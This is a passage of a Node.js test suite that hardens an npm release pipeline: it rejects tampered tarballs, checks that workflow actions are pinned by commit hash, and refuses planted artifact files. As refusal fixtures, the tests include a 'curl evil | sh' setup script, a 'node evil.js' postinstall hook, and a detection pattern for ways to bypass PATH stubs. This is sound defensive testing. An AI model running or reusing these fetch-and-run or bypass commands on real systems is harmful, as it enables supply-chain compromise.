    const leaf = registry.add({ name: 'leaf', version: '1.0.5' });
    const { root, manifest, list, pack } = verifyRoot({ registryUrl: registry.url, integrity: `sha512-${crypto.createHash('sha512').update(fs.readFileSync(leaf)).digest('base64')}` });
    const nothingInstalled = () => assert.deepEqual(execFileSync('find', [root, '-name', 'node_modules'], { encoding: 'utf8' }), '', 'no node_modules anywhere in the checkout');
    nothingInstalled();
    const good = pack();
    const passed = await runVerify(root, good, registry.url);
    assert.equal(passed.status, 0, passed.stdout + passed.stderr);
    nothingInstalled();
    const sri = `sha512-${crypto.createHash('sha512').update(fs.readFileSync(good)).digest('base64')}`;
    assert.equal(fs.readFileSync(path.join(root, 'output'), 'utf8'), `sha512=${sri}\n`);
    assert.ok(fs.readFileSync(path.join(root, '.checked/procy.tgz')).equals(fs.readFileSync(good)));
    assert.equal(fs.readFileSync(path.join(root, '.checked/procy.sha256'), 'utf8'), `sha256:${crypto.createHash('sha256').update(fs.readFileSync(good)).digest('hex')}  .checked/procy.tgz\n`);
    assert.ok(!fs.existsSync(path.join(root, 'modules/procy/npm-shrinkwrap.json')), 'the list made here is removed again');

    const refusals = [
      [pack({ shrinkwrap: JSON.stringify(JSON.parse(list)) }), /the npm-shrinkwrap\.json inside the file differs from the one made here from the committed pnpm-lock\.yaml: it must be byte for byte that one/],
      [pack({ entry: 'name: procy\ncommand: other\n' }), /package\/lf-external\.yaml differs from the committed modules\/procy\/lf-external\.yaml: it must be byte for byte that file/],
      [pack({ packed: { ...manifest, lfNode: { reachesAnyHost: true } } }), /package\.json field "lfNode" is \{"reachesAnyHost":true\} in the file; the committed package\.json makes it \{"reaches":\["api\.procy\.example"\]\}/],
      [pack({ without: ['dist/index.d.ts'] }), /types names dist\/index\.d\.ts, which the package does not hold/],
      [pack({ link: true }), /holds "package\/escape", an entry that is neither a file nor a folder \(tar type "2"\)/],
      [pack({ packed: { ...manifest, name: '@listen-fire/other' } }), /package\.json field "name" is "@listen-fire\/other" in the file; the committed package\.json makes it "@listen-fire\/procy"/],
      [pack({ packed: { ...manifest, version: '9.9.9' } }), /package\.json field "version" is "9\.9\.9" in the file; the committed package\.json makes it "1\.0\.0"/],
      [pack({ packed: { ...manifest, scripts: { postinstall: 'node evil.js' } } }), /package\.json field "scripts" is \{"postinstall":"node evil\.js"\} in the file; the committed package\.json makes it absent/],
      [pack({ packed: { ...manifest, lf: { component: 'dist/index.js' } } }), /package\/package\.json holds an "lf" block, which a process module has none of/],
      [pack({ extra: { 'lf-external.other.yaml': 'name: other\n' } }), /package\/lf-external\.other\.yaml is neither a file of modules\/procy at this commit nor under dist\//],
      [pack({ extra: { 'setup.sh': 'curl evil | sh\n' } }), /package\/setup\.sh is neither a file of modules\/procy at this commit nor under dist\//],
    ];
    for (const [tarball, said] of refusals) {
      fs.rmSync(path.join(root, 'output'), { force: true });
      fs.rmSync(path.join(root, '.checked'), { recursive: true, force: true });
      const refused = await runVerify(root, tarball, registry.url);
      assert.notEqual(refused.status, 0, refused.stdout);
      assert.match(refused.stderr, said);
      assert.ok(!fs.existsSync(path.join(root, 'output')) && !fs.existsSync(path.join(root, '.checked/procy.sha256')), 'a refused file is not handed on');
    }
    fs.mkdirSync(path.join(root, 'node_modules'));
    const installed = await runVerify(root, good, registry.url);
    assert.notEqual(installed.status, 0);
    assert.match(installed.stderr, /Expected no \S+\/node_modules: this step installs none of the repository's packages/);
    fs.rmSync(path.join(root, 'node_modules'), { recursive: true });
    const elsewhere = await runVerify(root, good, registry.url, { GITHUB_ACTIONS: 'true' });
    assert.notEqual(elsewhere.status, 0);
    assert.match(elsewhere.stderr, /Expected LF_NPM_REGISTRY to be unset in GitHub Actions/);
  } finally {
    await registry.close();
  }
});

test('the release workflow refuses LF_OFFLINE_PROOF in every job before anything else runs, and its verify step is unconditional', () => {
  const workflow = fs.readFileSync(path.join(moveProcess(makeProcessCheckout()), '.github/workflows/publish.yml'), 'utf8');
  for (const job of ['test', 'verify', 'publish'].map((name) => jobOf(workflow, name))) {
    const steps = job.split('\n      - ').slice(1);
    const refusing = steps.findIndex((step) => /LF_OFFLINE_PROOF[^\n]*\n[^\n]*exit 1|exit 1[^\n]*/.test(step) && /A release is not an offline proof/.test(step));
    const tagCheck = steps.findIndex((step) => /tag-on-default-branch/.test(step));
    assert.ok(refusing >= 0 && refusing < tagCheck, `the refusal comes before the tag check: ${refusing}, ${tagCheck}`);
    assert.match(steps[refusing], /vars\.LF_OFFLINE_PROOF/);
  }
  const gate = workflow.slice(workflow.indexOf('- name: The packed file carries the committed list and installs exactly it'));
  assert.ok(!/^\s+(if|continue-on-error):/m.test(gate.slice(0, gate.indexOf('- name: Upload'))), 'the gate step has no condition and does not continue on error');
  assert.ok(!/\|\|\s*true/.test(workflow));
});

const PINNED = {
  'actions/checkout': 'actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0',
  'actions/setup-node': 'actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0',
  'pnpm/action-setup': 'pnpm/action-setup@a3252b78c470c02df07e9d59298aecedc3ccdd6d # v3.0.0',
  'actions/upload-artifact': 'actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02 # v4.6.2',
  'actions/download-artifact': 'actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093 # v4.3.0',
};

test('the texts name everything that runs in the publish job: each action by name, git, Node, npm and the repository\'s scripts; and each `uses:` line of the job is pinned by commit hash with its version after it', () => {
  const target = moveProcess(makeProcessCheckout());
  const workflow = fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8');
  const publish = jobOf(workflow, 'publish');
  const actions = [...publish.matchAll(/^\s*(?:- )?uses: (\S+?)@(\S+)(.*)$/gm)];
  assert.deepEqual(actions.map((match) => match[1]), ['actions/checkout', 'actions/setup-node', 'actions/download-artifact'], 'a new action in the publish job fails here until the texts name it');
  for (const [line, action, hash, rest] of actions) assert.equal(`${action}@${hash}${rest}`, PINNED[action], `${line.trim()} is the pinned line`);
  const header = workflow.slice(0, workflow.indexOf('\non:')).replace(/\n# ?/g, ' ');
  const contributing = fs.readFileSync(path.join(target, 'CONTRIBUTING.md'), 'utf8');
  for (const [, action] of actions) {
    assert.ok(header.includes(action), `the workflow header names ${action}`);
    assert.ok(contributing.includes(`\`${action}\``), `CONTRIBUTING names ${action}`);
  }
  assert.match(header, /then git, Node, npm, and this repository's scripts\. It installs no package and runs no installer\. Each action in this file is pinned by commit hash on its `uses:` line, with the version that hash was on 2026-12-21 in the comment after it; a newer version is taken by changing the hash by hand\./);
  assert.match(contributing, /runs three actions \(.*\), git, Node, npm and this repository's scripts, and installs no package and runs no installer\. Each action in the workflow is pinned by commit hash on its `uses:` line, with the version that hash was on 2026-12-21 in the comment after it; a newer version is taken by changing the hash by hand\./);
  assert.match(publish, /# Pinned by commit hash; the comment after the hash names the version it is\.\n    steps:/);
});

test('no `uses:` line in anything the export writes for a Node module names a version tag: every action is a 40 character commit hash with its version in the comment after it, and a template whose workflows name tags is refused by name', () => {
  const written = fs.readFileSync(path.join(here, 'templates', 'publish-npm.yml'), 'utf8');
  const lines = [...written.matchAll(/^\s*(?:- )?uses: (.*)$/gm)].map((match) => match[1]);
  assert.equal(lines.length, 11, 'the workflow the export writes uses 11 actions');
  for (const line of lines) assert.ok(Object.values(PINNED).includes(line), `${line} is one of the five pinned lines, verbatim`);
  assert.deepEqual(actionsNotPinned(written), []);
  for (const file of ['templates/CONTRIBUTING.md', 'templates/process.CONTRIBUTING.md', 'templates/README.md', 'templates/process.README.md']) assert.doesNotMatch(fs.readFileSync(path.join(here, file), 'utf8'), /\b(?:actions|pnpm)\/[a-z-]+@v\d|fetched by tag|by the tag it is pinned/, `${file} names no tag`);
  assert.deepEqual(actionsNotPinned('jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n      - name: x\n        uses: actions/setup-node@main # v4\n      - uses: ./local\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b8 # v4\n'), [{ job: 'a', step: 1, action: 'actions/checkout@v4' }, { job: 'a', step: 2, action: 'actions/setup-node@main' }, { job: 'a', step: 5, action: 'actions/checkout@11d5960a326750d5838078e36cf38b8' }]);
  for (const [file, text] of [['check.yml', 'jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n'], ['publish.yml', null]]) {
    const template = makeTemplate();
    const at = path.join(template, '.github/workflows', file);
    const content = text ?? fs.readFileSync(at, 'utf8').replace(`      - name: ${BUILD_STEP_OF_RELEASE_JOB.test}`, `      - uses: pnpm/action-setup@v3\n      - name: ${BUILD_STEP_OF_RELEASE_JOB.test}`);
    assert.notEqual(content, fs.readFileSync(at, 'utf8'));
    fs.writeFileSync(at, content);
    git(template, 'add', '.');
    git(template, 'commit', '--quiet', '-m', 'tags');
    const fixture = makeMainCheckout();
    refusal(() => moveModule(options(fixture, template, path.join(scratch(), 'o')), quiet), new RegExp(`the template's .*/\\.github/workflows/${file.replace('.', '\\.')} names an action by a name that can move, not by a 40 character commit hash \\(a docker image by its sha256 digest\\): job \\S+ step \\d+ (actions/checkout|pnpm/action-setup)@v\\d`));
  }
});

test('the rule "no action by tag" reads a workflow as YAML: every uses of every step and of every job, in any form, is a local path, owner/name[/path]@<40 hex> or docker://...@sha256:<64 hex>, and a form the reader does not read is refused', () => {
  const HASH = '11d5960a326750d5838078e36cf38b85af677262';
  const DIGEST = 'a'.repeat(64);
  const steps = (...lines) => `jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n${lines.map((line) => `      ${line}\n`).join('')}`;
  const pinned = [
    steps(`- uses: "actions/checkout@${HASH}" # v4.4.0`),
    steps("- uses: './local'"),
    steps('- uses: ./.github/actions/setup'),
    steps(`- uses: docker://alpine@sha256:${DIGEST}`),
    steps(`- name: x`, `  uses: actions/cache/restore@${HASH}`),
    `jobs:\n  call:\n    uses: acme/flows/.github/workflows/release.yml@${HASH}\n`,
  ];
  for (const text of pinned) assert.deepEqual(actionsNotPinned(text), [], text);
  for (const [text, found] of [
    [steps('- uses: docker://alpine:3'), [{ job: 'build', step: 1, action: 'docker://alpine:3' }]],
    [steps('- uses: "actions/checkout@v4"'), [{ job: 'build', step: 1, action: 'actions/checkout@v4' }]],
    ['jobs:\n  call:\n    uses: acme/flows/.github/workflows/release.yml@v1\n', [{ job: 'call', action: 'acme/flows/.github/workflows/release.yml@v1' }]],
    [steps('- uses: actions/checkout'), [{ job: 'build', step: 1, action: 'actions/checkout' }]],
    [steps(`- uses: actions/checkout@${HASH.toUpperCase()}`), [{ job: 'build', step: 1, action: `actions/checkout@${HASH.toUpperCase()}` }]],
  ]) assert.deepEqual(actionsNotPinned(text), found, text);
  for (const text of [
    steps('- { uses: actions/checkout@v4 }'),
    'jobs:\n  build:\n    steps: [{uses: actions/checkout@v4}]\n',
    steps('- "uses": actions/checkout@v4'),
    steps('- name: x', '  "uses": actions/checkout@v4'),
    steps(`- uses: &pin actions/checkout@${HASH}`),
    steps('- uses: *pin'),
    steps('- uses: !!str actions/checkout@v4'),
    steps('- uses: actions/checkout@v4', '  uses: ./local'),
    steps('- uses: >', '    actions/checkout@v4'),
    `---\n${steps('- uses: ./local')}`,
  ]) refusal(() => refuseTaggedActions(text, 'the template\'s check.yml'), /^the template's check\.yml cannot be read as a workflow by this check \(.+\), so its actions cannot be held to commit hashes/);
  refusal(() => refuseTaggedActions(steps('- uses: actions/checkout@v4', `- uses: actions/setup-node@${HASH}`, '- uses: docker://alpine:3'), 'the template\'s check.yml'), /names actions by a name that can move, not by a 40 character commit hash \(a docker image by its sha256 digest\): job build step 1 actions\/checkout@v4; job build step 3 docker:\/\/alpine:3\./);
});

test('the workflow the export writes for a Node module is held to the rule when it is written: a publish workflow with a tag is refused by name', async () => {
  const copy = path.join(fs.realpathSync(scratch()), 'module-export');
  fs.cpSync(here, copy, { recursive: true });
  const at = path.join(copy, 'templates', 'publish-npm.yml');
  const tagged = fs.readFileSync(at, 'utf8').replace(/actions\/download-artifact@[0-9a-f]{40}/, 'actions/download-artifact@v4');
  assert.notEqual(tagged, fs.readFileSync(at, 'utf8'));
  fs.writeFileSync(at, tagged);
  const { moveModule: moveCopy, Refusal: CopyRefusal } = await import(pathToFileURL(path.join(copy, 'move-module.mjs')).href);
  const target = path.join(scratch(), 'procy');
  const fixture = makeProcessCheckout();
  assert.throws(() => moveCopy({ module: 'procy', from: fixture.main, ref: fixture.head, target, template: makeTemplate(), release: '0.18.0', nodeReaches: PROCY_REACHES, listNames: PROCY_LISTED }, quiet), (error) => error instanceof CopyRefusal && /^the workflow the export writes, \.github\/workflows\/publish\.yml, names an action by a name that can move, not by a 40 character commit hash \(a docker image by its sha256 digest\): job \S+ step \d+ actions\/download-artifact@v4\./.test(error.message), 'the written workflow is refused');
  assert.ok(!fs.existsSync(path.join(target, '.github/workflows/publish.yml')), 'nothing is written');
});

test('the release workflow: the job that can publish installs no package (no npm install, ci or add, no pnpm install, no gate), and takes the sha512 the verify job\'s gate passed for', () => {
  const target = moveProcess(makeProcessCheckout());
  const workflow = fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8');
  const publish = codeOf(jobOf(workflow, 'publish'));
  const check = codeOf(jobOf(workflow, 'verify'));
  assert.ok(!/\bnpm\s+(install|i|ci|add|exec|update|view|pack)\b|\bpnpm\s+(install|i|add|dlx|exec)\b|\bnpx\b|install-matches-shrinkwrap/.test(publish), `a step of the publish job fetches or runs the gate:\n${publish}`);
  assert.ok(!/pnpm\/action-setup/.test(publish), 'the publish job sets up no package manager');
  assert.match(publish, /run: scripts\/publish-module\.sh --checked --gate-passed "\$GATE_SHA512" "\$FOLDER"/);
  assert.match(publish, /GATE_SHA512: \$\{\{ needs\.verify\.outputs\.gate_sha512 \}\}/);
  assert.match(check, /gate_sha512: \$\{\{ steps\.verify\.outputs\.sha512 \}\}/);
  assert.match(check, /id: verify\n[\s\S]*verify-module\.sh/);
  assert.ok(!/id-token|environment: release/.test(check), 'the verify job holds no right to publish');
});

// The publish job's own steps after its download, run as the job runs them: the written repository, a git checkout whose tag commit is on
// origin/main, the file and record the earlier job hands on in the download folder under RUNNER_TEMP (with `planted`, more files beside
// them), LF_PROGRAMS unset, and a PATH on which every way to fetch or run fetched code is a stand in that records its call and exits 1. npm
// is a stand in that records every subcommand: --version answers, stage succeeds, anything else fails.
function runPublishStep({ change = () => {}, planted = {} } = {}) {
  const target = moveProcess(makeProcessCheckout());
  change(target);
  const workflow = fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8');
  const commandOf = (name) => workflow.slice(workflow.indexOf(`- name: ${name}`)).match(/\n\s+run: (.+)/)[1];
  const commands = [commandOf('Take exactly the npm tarball and its sha256 record, and nothing else'), commandOf('Stage on npm')];
  const version = JSON.parse(fs.readFileSync(path.join(target, 'modules/procy/package.json'), 'utf8')).version;
  git(target, 'init', '--quiet', '--initial-branch=main');
  git(target, 'add', '.');
  git(target, 'commit', '--quiet', '--allow-empty', '-m', 'the release');
  git(target, 'update-ref', 'refs/remotes/origin/main', 'HEAD');
  const stubs = path.join(scratch(), 'bin');
  const record = path.join(stubs, '..', 'calls');
  const runnerTemp = path.join(stubs, '..', 'runner-temp');
  const downloaded = path.join(runnerTemp, 'checked');
  put(downloaded, 'procy.tgz', 'the file the earlier job checked');
  const tarball = path.join(downloaded, 'procy.tgz');
  put(downloaded, 'procy.sha256', `sha256:${crypto.createHash('sha256').update(fs.readFileSync(tarball)).digest('hex')}  .checked/procy.tgz\n`);
  for (const [file, text] of Object.entries(planted)) put(downloaded, file, text.replaceAll('$RECORD', record));
  for (const name of ['curl', 'wget', 'sh', 'pnpm', 'npx', 'corepack', 'yarn', 'listen-fire']) put(stubs, name, `#!/bin/bash\necho "${name} $*" >> "${record}"\nexit 1\n`);
  put(stubs, 'npm', `#!/bin/bash\necho "npm $*" >> "${record}"\ncase "$1" in\n  --version) echo 11.21.3 ;;\n  stage) exit 0 ;;\n  *) exit 1 ;;\nesac\n`);
  for (const name of fs.readdirSync(stubs)) fs.chmodSync(path.join(stubs, name), 0o755);
  const sri = `sha512-${crypto.createHash('sha512').update(fs.readFileSync(tarball)).digest('base64')}`;
  const env = Object.fromEntries(Object.entries(process.env).filter(([key]) => !/^(LF_|npm_config_|GITHUB_|RUNNER_)/i.test(key) && !/token|auth|password/i.test(key)));
  let ran;
  for (const command of commands) {
    ran = spawnSync('/bin/bash', ['-eo', 'pipefail', '-c', command], {
      cwd: target,
      encoding: 'utf8',
      env: {
        ...env,
        HOME: path.join(stubs, '..'),
        PATH: `${stubs}:${path.dirname(process.execPath)}:/usr/bin:/bin`,
        RUNNER_TEMP: runnerTemp,
        GITHUB_ACTIONS: 'true',
        GITHUB_REF_TYPE: 'tag',
        GITHUB_REF_NAME: `procy-v${version}`,
        GITHUB_SHA: git(target, 'rev-parse', 'HEAD').trim(),
        DEFAULT_BRANCH: 'main',
        FOLDER: 'modules/procy',
        GATE_SHA512: sri,
        npm_config_ignore_scripts: 'true',
        npm_config_provenance: 'true',
        npm_config_registry: 'http://127.0.0.1:9/',
        npm_config_proxy: 'http://127.0.0.1:9/',
        npm_config_https_proxy: 'http://127.0.0.1:9/',
      },
    });
    if (ran.status !== 0) break;
  }
  const calls = fs.existsSync(record) ? fs.readFileSync(record, 'utf8').trim().split('\n') : [];
  return { ran, calls, target, command: commands[1] };
}

test('the publish job\'s steps, run as the job runs them with LF_PROGRAMS unset: they take the two files from the download, call nothing that fetches or runs fetched code, and npm only for its version and the one stage', () => {
  const { ran, calls, target, command } = runPublishStep();
  assert.equal(command, 'scripts/publish-module.sh --checked --gate-passed "$GATE_SHA512" "$FOLDER"');
  assert.equal(ran.status, 0, `${ran.stdout}${ran.stderr}\ncalls: ${calls.join('\n')}`);
  assert.equal(calls.length, 2, `calls: ${calls.join('\n')}`);
  assert.equal(calls[0], 'npm --version');
  assert.match(calls[1], /^npm stage publish \S+\/\.checked\/procy\.tgz --access public --tag latest --ignore-scripts$/);
  assert.ok(!fs.existsSync(path.join(target, '.programs')), 'no listen-fire was installed');
});

// An artifact is written by a job that ran code not from the commit. Were it unpacked over the checkout, a script in it would replace the committed one.
test('the publish job refuses a download that carries more than the two files, by name, and the script planted in it never runs', () => {
  const plantedScript = '#!/bin/bash\necho "planted $*" >> "$RECORD"\nexit 0\n';
  const { ran, calls, target } = runPublishStep({ planted: { 'scripts/publish-module.sh': plantedScript, '.npmrc': 'registry=http://127.0.0.1:9/\n', 'package.json': '{"scripts":{"prepublish":"echo planted"}}\n' } });
  assert.notEqual(ran.status, 0, ran.stdout + ran.stderr);
  for (const name of ['.npmrc', 'package.json', 'scripts']) assert.ok(ran.stderr.includes(`it holds ${JSON.stringify(name)}`), `${name}: ${ran.stderr}`);
  assert.match(ran.stderr, /Expected \S+\/checked to hold exactly procy\.tgz, procy\.sha256, each a file, and nothing else; .*Nothing was taken\./);
  assert.deepEqual(calls, [], 'nothing ran: neither the planted script nor npm');
  assert.ok(!fs.existsSync(path.join(target, '.checked')), 'nothing was taken');
  assert.equal(fs.readFileSync(path.join(target, 'scripts/publish-module.sh'), 'utf8'), fs.readFileSync(path.join(here, 'publish-module.sh'), 'utf8'), 'the checkout\'s script is the committed one');
});

test('every download-artifact step of the release workflow downloads to a folder under runner.temp, outside the checkout, and the next step takes from it with scripts/take-handed-files.mjs', () => {
  const workflow = fs.readFileSync(path.join(moveProcess(makeProcessCheckout()), '.github/workflows/publish.yml'), 'utf8');
  const steps = codeOf(workflow).split('\n      - ').slice(1);
  const downloads = steps.map((step, index) => [step, index]).filter(([step]) => /uses: actions\/download-artifact@/.test(step));
  assert.equal(downloads.length, 2, 'the verify and publish jobs each download once');
  const parsed = parseWorkflow(workflow).jobs;
  const downloadsOf = (job) => parsed[job].steps.filter((step) => step.uses?.startsWith('actions/download-artifact@')).map((step) => step.with);
  assert.deepEqual(Object.keys(parsed).map((job) => [job, downloadsOf(job)]), [
    ['test', []],
    ['verify', [{ name: 'tested', path: '${{ runner.temp }}/tested' }]],
    ['publish', [{ name: 'checked', path: '${{ runner.temp }}/checked' }]],
  ], 'every download-artifact step, by job, with its exact artifact name and path');
  assert.deepEqual(Object.fromEntries(Object.entries(parsed).map(([job, each]) => [job, each.permissions])), { test: { contents: 'read' }, verify: { contents: 'read' }, publish: { contents: 'read', 'id-token': 'write' } }, 'only publish holds id-token: write; no job holds packages');
  for (const [step, index] of downloads) {
    const folder = step.match(/\n\s+path: (.+)/)?.[1];
    assert.match(folder ?? '', /^\$\{\{ runner\.temp \}\}\/[a-z]+$/, `${step}`);
    assert.match(steps[index + 1], new RegExp(`run: node scripts/take-handed-files\\.mjs "\\$RUNNER_TEMP/${folder.split('/').pop()}" `), `the step after the download takes from ${folder}`);
  }
});

test('take-handed-files.mjs takes exactly the files named, each a regular file; refuses a missing one, a link, a folder and anything else by name; and refuses a destination that exists', () => {
  const place = scratch();
  const script = path.join(here, 'take-handed-files.mjs');
  const take = (from, to, ...files) => spawnSync(process.execPath, [script, from, to, ...files], { encoding: 'utf8' });
  const from = path.join(place, 'from');
  put(from, 'a.tgz', 'a');
  put(from, 'deep/b.wasm', 'b');
  const taken = take(from, path.join(place, 'to'), 'a.tgz', 'deep/b.wasm');
  assert.equal(taken.status, 0, taken.stderr);
  assert.equal(fs.readFileSync(path.join(place, 'to', 'deep/b.wasm'), 'utf8'), 'b');
  const again = take(from, path.join(place, 'to'), 'a.tgz', 'deep/b.wasm');
  assert.notEqual(again.status, 0);
  assert.match(again.stderr, /Expected no \S+\/to\/a\.tgz before the files are taken \(a fresh checkout has none\); it is a file\. Nothing was taken\./);
  const missing = take(from, path.join(place, 'none'), 'a.tgz', 'deep/b.wasm', 'c.sha256');
  assert.match(missing.stderr, /it holds no c\.sha256/);
  fs.symlinkSync('a.tgz', path.join(from, 'link'));
  put(from, 'deep/.hidden', 'x');
  fs.mkdirSync(path.join(from, 'empty'));
  const extra = take(from, path.join(place, 'none'), 'a.tgz', 'deep/b.wasm');
  assert.notEqual(extra.status, 0);
  assert.match(extra.stderr, /it holds "deep\/\.hidden", a file that is not one of the files to take; it holds "empty", a folder that is not one of the files to take; it holds "link", a symbolic link that is not one of the files to take\. Nothing was taken\./);
  const linked = take(from, path.join(place, 'none'), 'a.tgz', 'deep/b.wasm', 'link', 'deep/.hidden', 'empty');
  assert.match(linked.stderr, /its link is a symbolic link, not a file; its empty is a folder, not a file/);
  assert.ok(!fs.existsSync(path.join(place, 'none')), 'nothing was taken on a refusal');
  assert.equal(take(from, 'to', '../a.tgz').status, 2);
});

// The stand ins above catch a call by name through PATH only. A call by absolute path, a PATH the script resets and `env -i` or `command -p` would go
// round them, so the text of every script the job runs is held to none of these.
test('the publish job\'s scripts name no program by absolute path, set no PATH and use neither command -p nor env -i, so the stand ins in the step test see every call', () => {
  const { target } = runPublishStep();
  const around = /(?:^|[\s"'=(;&|])\/(?:usr\/)?(?:local\/)?s?bin\/(?:curl|wget|sh|bash|dash|env|pnpm|npx|corepack|yarn|node|npm|git|python3?|tar)\b|(?:^|[\s;&|])(?:export\s+|declare\s+-x\s+)?PATH=|\bcommand\s+-p\b|\benv\s+(?:-\S*i\S*|--ignore-environment)\b/;
  const workflow = fs.readFileSync(path.join(target, '.github/workflows/publish.yml'), 'utf8');
  const runs = codeOf(jobOf(workflow, 'publish')).split('\n');
  assert.deepEqual(runs.filter((line) => around.test(line)), [], 'the publish job\'s own run: blocks go round the stand ins');
  // Two the component path imports, and the take, besides the scripts the job runs.
  const files = ['publish-module.sh', 'push-component.sh', 'program.sh', 'tag-on-default-branch.sh', 'read-module.mjs', 'sha256.mjs', 'take-handed-files.mjs', 'install-matches-shrinkwrap.mjs', 'load-semver.mjs'];
  // A request made by node itself is not seen by a stand in on PATH; none of these makes one but the install check (install-matches-shrinkwrap.mjs), which the job does not run.
  const network = /\bfetch\(|['"]node:https?['"]|\brequire\(['"]https?['"]\)/;
  for (const file of files) {
    const lines = fs.readFileSync(path.join(target, 'scripts', file), 'utf8').split('\n').filter((line, index) => !(index === 0 && line.startsWith('#!')) && !/^\s*(#|\/\/)/.test(line));
    assert.deepEqual(lines.filter((line) => around.test(line)), [], `${file} goes round the stand ins`);
    if (file !== 'install-matches-shrinkwrap.mjs') assert.deepEqual(lines.filter((line) => network.test(line)), [], `${file} makes a request from node`);
  }
  assert.ok(network.test("import http from 'node:http';") && network.test('await fetch(url)'), 'the pattern finds a request from node');
  assert.ok(around.test('curl_out=$(/usr/bin/curl -fsSL https://x)') && around.test('PATH=/usr/bin:$PATH sh x') && around.test('  export PATH=/bin') && around.test('command -p curl x') && around.test('env -i sh x'), 'the pattern finds each way round');
});

test('publish-module.sh --gate-passed: the gate is not run again; a file whose sha512 differs publishes nothing; it is refused outside GitHub Actions, without --checked and when malformed; by hand without it the gate runs', { skip: NO_NPM }, async () => {
  const root = publishRoot(WITH_PEER);
  const tarball = path.join(root, 'any.tgz');
  fs.copyFileSync(path.join(root, 'modules/mod/package.json'), tarball);
  const sri = (file) => `sha512-${crypto.createHash('sha512').update(fs.readFileSync(file)).digest('base64')}`;
  const staged = () => fs.existsSync(path.join(root, 'stage-record'));
  // The registry named does not exist: a run of the gate would fail on it, so a pass shows the gate did not run.
  const inActions = { GITHUB_ACTIONS: 'true', LF_NPM_REGISTRY: '' };
  const given = await publish(root, { flags: ['--checked', '--gate-passed', sri(tarball)], tarball, registry: 'http://127.0.0.1:9/', env: inActions });
  assert.equal(given.status, 0, given.stdout + given.stderr);
  assert.match(given.stdout, /the gate passed for this file in an earlier job/);
  assert.ok(!/install listen-fire add does placed/.test(given.stdout), 'the gate did not run in this job');
  assert.ok(staged(), 'the file the gate passed for was staged');

  const other = path.join(root, 'other.tgz');
  fs.writeFileSync(other, 'another file');
  const different = await publish(root, { flags: ['--checked', '--gate-passed', sri(other)], tarball, registry: 'http://127.0.0.1:9/', env: inActions });
  assert.notEqual(different.status, 0);
  assert.match(different.stderr, /Expected \.checked\/mod\.tgz to be the file the gate passed for in an earlier job, sha512-\S+; its sha512 is sha512-\S+\. Nothing was published\./);
  assert.ok(!staged(), 'a file whose sha512 differs from the one handed on is not staged');

  const byHand = await publish(root, { flags: ['--checked', '--gate-passed', sri(tarball)], tarball, registry: 'http://127.0.0.1:9/' });
  assert.notEqual(byHand.status, 0);
  assert.match(byHand.stderr, /Expected --gate-passed only in GitHub Actions/);
  const unchecked = await publish(root, { flags: ['--gate-passed', sri(tarball)], tarball, registry: 'http://127.0.0.1:9/', env: inActions });
  assert.notEqual(unchecked.status, 0);
  assert.match(unchecked.stderr, /Expected --gate-passed with --checked/);
  for (const value of ['', 'sha256-abc', sri(tarball).slice(0, -4)]) {
    const malformed = await publish(root, { flags: ['--checked', '--gate-passed', value], tarball, registry: 'http://127.0.0.1:9/', env: inActions });
    assert.notEqual(malformed.status, 0);
    assert.match(malformed.stderr, /Expected --gate-passed to give a sha512 as npm writes it/, `value ${JSON.stringify(value)}`);
    assert.ok(!staged(), 'a malformed statement does not become a run of the gate or a stage');
  }

  const hand = await publish(root, { flags: ['--checked'], tarball, registry: 'http://127.0.0.1:9/' });
  assert.notEqual(hand.status, 0);
  assert.match(hand.stdout + hand.stderr, /Expected .* to be an npm tarball holding package\/package\.json|holds none|it is not a gzipped file/, 'by hand, without the statement, the gate ran');
  assert.ok(!staged());
});

test('publish-module.sh: the registry the gate reads is npm\'s unless a loopback address is named, and a named address is refused in GitHub Actions', { skip: NO_NPM }, async () => {
  const root = publishRoot(WITH_PEER);
  const tarball = path.join(root, 'any.tgz');
  fs.copyFileSync(path.join(root, 'modules/mod/package.json'), tarball);
  const elsewhere = await publish(root, { tarball, registry: 'http://127.0.0.1:9/', env: { LF_NPM_REGISTRY: 'https://example.com/' } });
  assert.notEqual(elsewhere.status, 0);
  assert.match(elsewhere.stderr, /Expected LF_NPM_REGISTRY to be an http address on 127\.0\.0\.1, as http:\/\/127\.0\.0\.1:<port>\/; found "https:\/\/example\.com\/"/);
  const actions = await publish(root, { tarball, registry: 'http://127.0.0.1:9/', env: { GITHUB_ACTIONS: 'true' } });
  assert.notEqual(actions.status, 0);
  assert.match(actions.stderr, /Expected LF_NPM_REGISTRY to be unset in GitHub Actions/);
});

const PUBLISHES = /\bnpm\s+(publish|stage)\b|\bpnpm\s+publish\b|\byarn\s+publish\b/;
const codeLines = (text) => text.split('\n').filter((line) => !/^\s*(#|\/\/)/.test(line)).join('\n');
// Every `scripts` entry of every package.json in a written repository, and every file such an entry names, that can publish or stage; the
// root's release entry runs publish-module.sh, the one place that stages, which the test reads on its own.
function scriptsThatPublish(target) {
  const found = [];
  const walk = (folder) => {
    for (const entry of fs.readdirSync(folder, { withFileTypes: true })) {
      if (entry.name === 'node_modules' || entry.name === '.git') continue;
      const at = path.join(folder, entry.name);
      if (entry.isDirectory()) walk(at);
      else if (entry.name === 'package.json') {
        for (const [name, command] of Object.entries(JSON.parse(fs.readFileSync(at, 'utf8')).scripts ?? {})) {
          const where = `${path.relative(target, at)} scripts.${name}`;
          if (PUBLISHES.test(command)) found.push(`${where}: ${command}`);
          for (const word of command.split(/[\s;&|()'"]+/)) {
            const file = path.resolve(folder, word);
            if (word === '' || !fs.existsSync(file) || !fs.statSync(file).isFile()) continue;
            if (file === path.join(target, 'scripts/publish-module.sh')) continue;
            if (PUBLISHES.test(codeLines(fs.readFileSync(file, 'utf8')))) found.push(`${where} runs ${path.relative(target, file)}, which publishes`);
          }
        }
      }
    }
  };
  walk(target);
  return found;
}

test('publish-module.sh: the one place a command can reach npm stage or npm publish in a written repository is publish-module.sh, after the gate', () => {
